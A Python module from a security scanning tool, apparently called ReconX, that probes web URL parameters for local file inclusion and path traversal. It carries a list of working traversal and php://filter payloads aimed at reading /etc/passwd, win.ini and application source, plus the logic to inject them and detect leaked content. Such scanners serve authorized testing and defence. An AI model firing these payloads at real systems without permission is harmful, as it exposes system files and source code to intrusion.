"""
Local File Inclusion (LFI) & Path Traversal Scanner Module for ReconX.

This module probes web-application URL parameters for Local File Inclusion
and directory/path-traversal vulnerabilities.  It injects a curated set of
traversal payloads (targeting ``/etc/passwd`` and Windows ``win.ini``, plus
PHP ``php://filter`` wrappers) into candidate parameters and inspects the
response body for high-confidence file-content signatures (e.g. the
``root:...:0:0:`` line of ``/etc/passwd``).  Content validation is used to
minimise false positives — a bare HTTP 200 or an SPA catch-all page is never
flagged.

⚠️  ETHICAL USE DISCLAIMER:
    This tool is intended for **authorized** security testing and educational
    purposes ONLY.  You MUST have explicit, written permission from the owner
    of any system before scanning it.  Unauthorized access to or testing of
    computer systems is illegal under the Computer Fraud and Abuse Act (CFAA)
    and similar laws worldwide.  The authors assume no liability for misuse.
    Always obtain proper authorisation and follow responsible disclosure.
"""

from __future__ import annotations

import asyncio
import re
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

from reconx.core.logger import get_module_logger
from reconx.core.models import LFIResult, ModuleResult
from reconx.modules.base import ReconModule
from reconx.utils.network import fetch_url

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

#: Built-in parameter names commonly used for file/path inclusion.
BUILTIN_PARAMS: list[str] = [
    "file", "page", "path", "document", "doc", "include", "inc", "template",
    "tpl", "view", "content", "load", "read", "download", "filename", "name",
    "dir", "folder", "lang", "locale", "action", "site",
]

#: Traversal / wrapper payloads targeting /etc/passwd, win.ini and php filters.
PAYLOADS: list[str] = [
    "../../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252fetc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "..\\..\\..\\windows\\win.ini",
]

#: Signature for a leaked /etc/passwd file (root account line).
PASSWD_PATTERN: re.Pattern[str] = re.compile(r"root:.*?:0:0:")

#: Signature markers for a leaked Windows win.ini file.
WIN_INI_MARKERS: tuple[str, ...] = ("[fonts]", "[extensions]")

#: A long base64 blob signals a successful php://filter base64 read.
BASE64_BLOB_PATTERN: re.Pattern[str] = re.compile(r"[A-Za-z0-9+/]{120,}={0,2}")


class LFIScanner(ReconModule):
    """Local file inclusion & path-traversal detection scanner.

    Tests query parameters of the target (and any URLs discovered by upstream
    modules such as ``dirbrute`` / ``wayback``) for LFI by injecting traversal
    payloads and content-validating the responses.  Findings are written to
    ``context['lfi']``.

    Attributes:
        name: Module identifier string.
        description: Human-readable module description.
    """

    name: str = "lfi"
    description: str = "Local file inclusion & path traversal detection"

    def __init__(self, config: Any) -> None:
        super().__init__(config)
        self.logger = get_module_logger(self.name)

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def run(
        self,
        target: str,
        context: dict[str, Any] | None = None,
    ) -> ModuleResult:
        """Execute the LFI / path-traversal scan against *target*.

        Args:
            target: The base target (hostname or URL).
            context: Shared context dict.  URLs from ``context`` (e.g.
                ``dirbrute`` / ``wayback`` results) are folded into the
                candidate set.  Results are written to ``context['lfi']``.

        Returns:
            A ``ModuleResult`` summarising findings from the scan.
        """
        start = self.now()
        context = context if context is not None else {}
        results: list[LFIResult] = []

        try:
            self.logger.info("Starting LFI scan on %s", target)

            opts = getattr(self.config, "module_options", {}).get(self.name, {})
            extra_params: list[str] = list(opts.get("params", []) or [])

            base_url = self._normalize_http(target)
            urls = self._collect_urls(base_url, context)

            # Candidate parameter names = builtins + extras + those seen in URLs.
            candidate_params = self._candidate_params(urls, extra_params)
            self.logger.info(
                "LFI scan: %d URL(s), %d candidate param(s)",
                len(urls),
                len(candidate_params),
            )

            semaphore = asyncio.Semaphore(self.max_concurrency)
            tasks = [
                self._test_url(url, candidate_params, semaphore) for url in urls
            ]
            raw_results = await asyncio.gather(*tasks, return_exceptions=True)

            seen: set[tuple[str, str]] = set()
            for item in raw_results:
                if isinstance(item, BaseException):
                    self.logger.warning("LFI task raised: %s", item)
                    continue
                for finding in item:
                    key = (finding.parameter, finding.file_read)
                    if key in seen:
                        continue
                    seen.add(key)
                    results.append(finding)

            context[self.name] = results
            self.logger.info("LFI scan complete — %d finding(s)", len(results))
            return self.make_result(results, start)

        except Exception as exc:  # noqa: BLE001
            self.logger.error("LFI scan failed: %s", exc, exc_info=True)
            return self.make_result(
                results, start, status="error", error=str(exc)
            )

    # ------------------------------------------------------------------
    # Target / URL collection
    # ------------------------------------------------------------------

    @staticmethod
    def _normalize_http(target: str) -> str:
        """Normalise *target* to an http(s) URL."""
        target = target.strip()
        if target.startswith(("http://", "https://")):
            return target
        return "https://" + target

    def _collect_urls(
        self, base_url: str, context: dict[str, Any]
    ) -> list[str]:
        """Build a de-duplicated list of candidate URLs to test.

        Includes the base target plus any URLs surfaced by upstream modules
        in the shared context (entries may be strings, dicts with a ``url``
        key, or objects exposing a ``.url`` attribute).
        """
        seen: set[str] = set()
        urls: list[str] = []

        def _add(url: str) -> None:
            if not url:
                return
            norm = url.rstrip("/")
            if norm not in seen:
                seen.add(norm)
                urls.append(url)

        _add(base_url)

        for key in ("dirbrute", "wayback", "paramminer"):
            entry = context.get(key)
            entries: list[Any] = []
            if isinstance(entry, ModuleResult):
                entries = entry.results
            elif isinstance(entry, list):
                entries = entry
            for item in entries:
                url: str = ""
                if isinstance(item, str):
                    url = item
                elif isinstance(item, dict):
                    url = item.get("url", "")
                else:
                    url = getattr(item, "url", "")
                _add(url)

        return urls

    def _candidate_params(
        self, urls: list[str], extra_params: list[str]
    ) -> list[str]:
        """Return builtin params plus params present in the candidate URLs."""
        params: dict[str, None] = {}
        for name in BUILTIN_PARAMS:
            params[name] = None
        for name in extra_params:
            if name:
                params[name] = None
        for url in urls:
            for name in parse_qs(urlparse(url).query, keep_blank_values=True):
                params[name] = None
        return list(params.keys())

    # ------------------------------------------------------------------
    # Per-URL testing
    # ------------------------------------------------------------------

    async def _test_url(
        self,
        url: str,
        candidate_params: list[str],
        semaphore: asyncio.Semaphore,
    ) -> list[LFIResult]:
        """Test every candidate parameter on *url* for LFI / traversal."""
        findings: list[LFIResult] = []
        parsed = urlparse(url)
        existing = parse_qs(parsed.query, keep_blank_values=True)

        for param_name in candidate_params:
            local_seen: set[str] = set()
            for payload in PAYLOADS:
                test_url = self._inject_payload(
                    parsed, existing, param_name, payload
                )
                async with semaphore:
                    status, body, _ = await self._fetch(test_url)

                if status == 0 or not body:
                    continue

                file_read, evidence = self._detect(body)
                if file_read is None:
                    continue

                # De-dup per (parameter, file_read) within this URL too.
                if file_read in local_seen:
                    continue
                local_seen.add(file_read)

                findings.append(
                    LFIResult(
                        url=url,
                        parameter=param_name,
                        payload=payload,
                        file_read=file_read,
                        evidence=evidence,
                        severity="high",
                    )
                )
                self.logger.info(
                    "LFI confirmed: %s | param=%s | file=%s",
                    url,
                    param_name,
                    file_read,
                )

        return findings

    # ------------------------------------------------------------------
    # Detection / content validation
    # ------------------------------------------------------------------

    def _detect(self, body: str) -> tuple[str | None, str]:
        """Content-validate *body* for a successful file read.

        Returns ``(file_read, evidence)`` where ``file_read`` identifies the
        leaked resource (e.g. ``/etc/passwd``), or ``(None, "")`` if no
        high-confidence signature matched.
        """
        # /etc/passwd — the root account line is a strong, low-FP signature.
        match = PASSWD_PATTERN.search(body)
        if match:
            return "/etc/passwd", match.group(0)[:200]

        # Windows win.ini — require a known section marker.
        low = body.lower()
        for marker in WIN_INI_MARKERS:
            if marker in low:
                idx = low.find(marker)
                return "windows/win.ini", body[idx:idx + 200]

        # php://filter base64 read — a long contiguous base64 blob.
        blob = BASE64_BLOB_PATTERN.search(body)
        if blob:
            snippet = blob.group(0)
            return (
                "php://filter (base64 source)",
                snippet[:120] + ("..." if len(snippet) > 120 else ""),
            )

        return None, ""

    # ------------------------------------------------------------------
    # Utilities
    # ------------------------------------------------------------------

    def _inject_payload(
        self,
        parsed: Any,
        existing: dict[str, list[str]],
        param_name: str,
        payload: str,
    ) -> str:
        """Build a URL with *payload* set as the value of *param_name*.

        Other existing parameters keep their original values so the request
        remains as valid as possible from the application's perspective.
        """
        merged: dict[str, str] = {}
        for key, values in existing.items():
            merged[key] = values[0] if values else ""
        merged[param_name] = payload

        new_query = urlencode(merged, safe="/:%\\.")
        return urlunparse(
            (
                parsed.scheme,
                parsed.netloc,
                parsed.path,
                parsed.params,
                new_query,
                parsed.fragment,
            )
        )

    async def _fetch(self, url: str) -> tuple[int, str, dict[str, str]]:
        """Fetch *url* via the project's ``fetch_url`` seam.

        Isolated as a small method so tests can patch the HTTP layer.
        Returns ``(0, "", {})`` on any failure.
        """
        try:
            status, body, headers = await fetch_url(
                url,
                method="GET",
                headers={},
                timeout=int(self.timeout),
                follow_redirects=True,
                verify_ssl=False,
            )
            return status, body, headers
        except Exception as exc:  # noqa: BLE001
            self.logger.debug("Fetch error for %s: %s", url, exc)
            return 0, "", {}
